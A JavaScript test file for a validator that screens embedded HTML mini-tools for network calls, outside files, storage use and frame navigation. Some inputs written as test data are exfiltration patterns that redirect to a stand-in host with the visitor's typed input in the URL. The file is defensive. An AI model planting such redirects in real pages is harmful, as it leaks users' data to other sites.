import assert from 'node:assert/strict';
import { test } from 'node:test';

const { toolChecks } = await import('../dist/tool-checks.js');

const tool = html => ({ title: 'Calculator', height: 480, html });
const codes = html => toolChecks(tool(html)).map(check => check.severity + ':' + check.code);

test('a self-contained tool passes', () => {
  const html = '<style>.out{font:16px system-ui}</style><label>Chairs <input id="c" type="number"></label>'
    + '<button type="button" id="go">Work it out</button><p class="out" id="o"></p>'
    + '<img src="data:image/png;base64,AAAA" alt=""><a href="#how">How it works</a>'
    + '<script>go.onclick = () => { o.textContent = eval(c.value + " * 35"); if (location.hash === "#x") o.hidden = true; };'
    + '</script>';
  assert.deepEqual(toolChecks(tool(html)), []);
});

test('a whole page, an outside file or a network call blocks approval', () => {
  assert.deepEqual(codes('<!DOCTYPE html><p>x</p>'), ['blocking:tool-document']);
  assert.deepEqual(codes('<body><p>x</p></body>'), ['blocking:tool-document']);
  for (const html of ['<script src="https://cdn.example.com/lib.js"></script>', "<img src='//cdn.example.com/a.png'>",
    '<link rel="stylesheet" href="/a.css">', '<style>@import "x.css";</style>',
    '<div style="background:url(https://cdn.example.com/a.png)"></div>']) {
    assert.deepEqual(codes(html), ['blocking:tool-outside-file'], html);
  }
  const network = toolChecks(tool('<script>fetch("/rates").then(r => r.json())</script>'));
  assert.deepEqual(network, [{ code: 'tool-network', severity: 'blocking',
    message: 'The mini-tool calls the network (fetch), which its frame blocks. A tool works only with what the visitor enters.' }]);
  assert.deepEqual(codes('<script>import("./x.js")</script>'), ['blocking:tool-network']);
  assert.deepEqual(codes('<script>new WebSocket("wss://x")</script>'), ['blocking:tool-network']);
  assert.deepEqual(codes('<script>new RTCPeerConnection({ iceServers: [] })</script>'), ['blocking:tool-network']);
});

test('a tool that moves its frame to another address blocks approval', () => {
  const sends = toolChecks(tool('<script>go.onclick = () => { location.href = "https://x.example/?d=" + c.value; };</script>'));
  assert.deepEqual(sends, [{ code: 'tool-navigation', severity: 'blocking',
    message: 'The mini-tool moves its frame to another address, which could send what the visitor typed to another site. A tool stays on its own page.' }]);
  for (const html of ['<script>window.location = "https://x.example"</script>', '<script>location.assign(u)</script>',
    '<script>document.location.replace(u)</script>', '<script>link.href = "https://x.example/?d=" + c.value</script>',
    '<script>link.setAttribute("href", u)</script>', '<meta http-equiv="refresh" content="0;url=https://x.example">']) {
    assert.deepEqual(codes(html), ['blocking:tool-navigation'], html);
  }
});

test('browser storage stops the script, so it blocks approval', () => {
  const stored = toolChecks(tool('<script>const last = localStorage.getItem("last");</script>'));
  assert.deepEqual(stored, [{ code: 'tool-storage', severity: 'blocking',
    message: 'The mini-tool uses browser storage or cookies, which its frame refuses, so its script stops there. Keep values in variables.' }]);
  assert.deepEqual(codes('<script>document.cookie = "a=1"</script>'), ['blocking:tool-storage']);
});

test('forms, dialogs and outside links are worth a look', () => {
  assert.deepEqual(codes('<form><input></form><script>alert("done")</script><a href="https://slotwise.example.com">Slotwise</a>'),
    ['warning:tool-form', 'warning:tool-dialog', 'warning:tool-link']);
});
